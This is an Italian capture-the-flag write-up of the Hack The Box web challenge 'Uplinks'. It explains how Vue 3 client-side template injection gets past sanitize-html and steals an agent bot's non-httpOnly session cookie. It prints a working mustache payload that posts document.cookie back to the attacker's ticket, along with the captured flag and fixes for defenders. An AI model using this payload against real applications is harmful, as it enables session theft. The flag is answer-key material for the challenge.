# Uplinks — Writeup

- **Piattaforma:** Hack The Box
- **Categoria:** Web
- **Stack:** Node.js / Express + EJS + Vue 3, bot Puppeteer (Chromium) — su Windows
- **Vulnerabilità:** Vue 3 **CSTI** (Client-Side Template Injection) nella vista dell'agente, che aggira il sanitizer HTML
- **Target:** `http://154.57.164.78:39263` (istanza temporanea)
- **Flag:** `HTB{vu3_t3mpl4t35_d0nt_c4r3_4b0ut_s4n1t1z3r5_cd826f568bb0c7232c81df9a720600e5}`

---

## 1. Ricognizione

Stack **Express** (`X-Powered-By: Express`), portale "LineWave Customer Portal" con
registrazione aperta e area protetta.

- `/register` (campi `username`, `password`, `account`), `/login`, `/support`, `/dashboard`.
- `POST /tickets` apre un "network-care case"; i ticket compaiono in "Open cases".
- Header custom `X-Debug-Info: /.well-known/qa/<token>/openapi.json`.
- Commento HTML nelle pagine: *"debug snapshot (config + sample credentials) left at
  `/staging/<token>/inventory.json` until the audit is done"*.

## 2. I depistaggi (e come li abbiamo esclusi)

Gran parte del tempo è stata spesa su piste volutamente piantate dall'autore:

| Pista | Perché sembrava buona | Come l'abbiamo esclusa |
|---|---|---|
| `openapi.json` / `inventory.json` "export pending" | Header + commento li indicavano come file con credenziali | **Ogni metodo HTTP (GET/POST/PUT/DELETE…) → 200 con la stessa esca** → endpoint-stub hardcoded, mai popolato |
| Token esadecimali (`07b2141270`, `bddee8fe06`) | Sembravano derivabili | Nessun match con md5/sha1/sha256 dei nomi → casuali per-deploy |
| Path traversal su `/css/` e `/staging/` | Static middleware, target Windows | Tutti i payload `%2f`/`%5c` → 404 |
| IDOR su `/tickets/:id` | Contatore globale a 10042 | `findUserTicket` filtra per owner → ticket legati alla sessione |
| Privesc / mass-assignment in `/register` | Campo `account`, ruolo "agent" | `createUser` ignora campi extra, forza `role: 'Customer'` |
| NoSQL injection sul login | App Express | `verifyUser` usa `Map` + `bcrypt.compare`, niente DB query |
| XSS classico nel ticket (`<img onerror>`, `<script>`) | Ticket renderizzato lato agente | **`sanitize-html`** rimuove tag/attributi non in whitelist |

Il salto di qualità è arrivato **leggendo il sorgente** (HTB fornisce il bundle `/challenge`),
invece di continuare a tirare payload alla cieca.

## 3. La vulnerabilità vera (dal sorgente)

Quattro fatti nel codice si combinano nella catena di exploit:

**a) Esiste un bot agente** — [`bot.js`](challenge/bot.js): 700 ms dopo la creazione di un
ticket, un Chromium headless visita `/agent/tickets/<id>`:
```js
setTimeout(() => visit(ticket.id)..., 700);   // ticketController.create
```

**b) Il cookie dell'agente È la flag, ed è leggibile da JS** — [`config/agent.js`](challenge/config/agent.js):
```js
const sessionToken = fs.readFileSync('flag.txt').trim();   // = la FLAG
// bot.js imposta questo cookie con httpOnly: false
await page.setCookie({ name: 'session_token', value: sessionToken, httpOnly: false });
```
`httpOnly: false` ⇒ `document.cookie` nel browser dell'agente contiene la flag.

**c) La vista agente monta Vue sul pannello dei messaggi** — [`agent_ticket.ejs`](challenge/views/agent_ticket.ejs):
```html
<section id="app" class="panel">
    ... <div><%- message.body %></div> ...
</section>
<script type="module">
  import { createApp } from "/vendor/vue.esm-browser.prod.js";
  createApp({...}).mount("#app");   // build COMPLETA con compiler
</script>
```
Vue compila l'**innerHTML di `#app` come template** → qualsiasi `{{ ... }}` nei messaggi
viene **valutato come espressione**.

**d) Il sanitizer non ferma le mustache** — [`models/store.js`](challenge/models/store.js):
```js
allowedTags: ['b','i','strong','em','p','br','code'], allowedAttributes: {}
```
`sanitize-html` elimina `<script>`/`onerror` (per questo l'XSS classico fallisce), **ma `{{...}}`
è puro testo e sopravvive intatto**.

→ Iniettando una mustache Vue nel campo **`message`** di un ticket, otteniamo
**esecuzione di JS nel browser dell'agente**, con la flag a portata di `document.cookie`.

## 4. Exploit (self-contained, senza OOB)

Non serve webhook.site/interactsh: facciamo eseguire all'agente un `fetch` che **risponde al
nostro stesso ticket** con `document.cookie`. Poi lo rileggiamo noi come proprietari del ticket,
via `GET /api/tickets/:id/messages`.

Payload (campo `message`):
```
{{({}).constructor.constructor("fetch(location.pathname+'/reply',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({message:document.cookie})})")()}}
```

Dettagli:
- **`({}).constructor.constructor`** = `Function`. In Vue 3 il classico `constructor.constructor`
  spesso non risolve sul proxy del componente; prenderlo da un **object literal** è affidabile.
  (Nel nostro run il primo tentativo con `constructor.constructor` non è scattato; la variante
  con object literal sì.)
- **`location.pathname`** = `/agent/tickets/<id>` → non serve indovinare l'ID: l'agente risponde
  al ticket che sta guardando.
- Il `fetch` same-origin include il cookie `agent_access` → passa `requireAgent`.
- `document.cookie` = `session_token=HTB{...}` → finisce come messaggio sul nostro ticket.

### Esecuzione
```bash
./29_vue_csti.sh
# [*] Ticket 10043 <- payload: {{({}).constructor.constructor(...
# ...
# ################# FLAG #################
# HTB{vu3_t3mpl4t35_d0nt_c4r3_4b0ut_s4n1t1z3r5_...}
```

Lo script: registra+login → crea un ticket per ogni variante di payload Vue 3 → fa polling su
`/api/tickets/:id/messages` finché l'agente non risponde con `HTB{...}`.

## 5. Flag

```
HTB{vu3_t3mpl4t35_d0nt_c4r3_4b0ut_s4n1t1z3r5_cd826f568bb0c7232c81df9a720600e5}
```

---

## Timeline degli script

| Fase | Script | Esito |
|------|--------|-------|
| Ricognizione | `01`,`03`,`05`,`11`,`12_dirsearch`,`14_ffuf` | Express; /dashboard,/support dietro login |
| Auth + mappatura | `15_auth_recon`,`16_explore_auth` | form `/tickets`, campi, cookie di sessione |
| Depistaggi | `17`–`26` (SSTI, export, traversal, IDOR, privesc, NoSQLi) | tutti esclusi |
| Export = stub | probe metodi HTTP | 200 su ogni metodo → esca hardcoded |
| **Sorgente** | download `/challenge` | individuata la catena bot + Vue + sanitizer |
| **Exploit** | `29_vue_csti` | flag via Vue CSTI |

## Takeaway
1. **`<%- %>` (EJS unescaped) + `createApp().mount()` su contenuto utente = CSTI.** Montare Vue
   su un nodo che contiene input non fidato rende l'innerHTML un template eseguibile.
2. **Un sanitizer HTML non è una difesa contro la template injection**: `{{...}}` è testo valido,
   passa qualsiasi whitelist di tag. Il fix è non montare Vue su contenuto server-side non fidato
   (o usare `v-pre`/escaping delle mustache / build runtime-only).
3. **`httpOnly: false` su un cookie-segreto** è fatale appena c'è un qualsiasi XSS/CSTI.
4. **Leggere il sorgente quando è disponibile** (HTB lo fornisce per le web challenge) batte ore
   di fuzzing alla cieca: i depistaggi erano progettati per resistere al black-box.
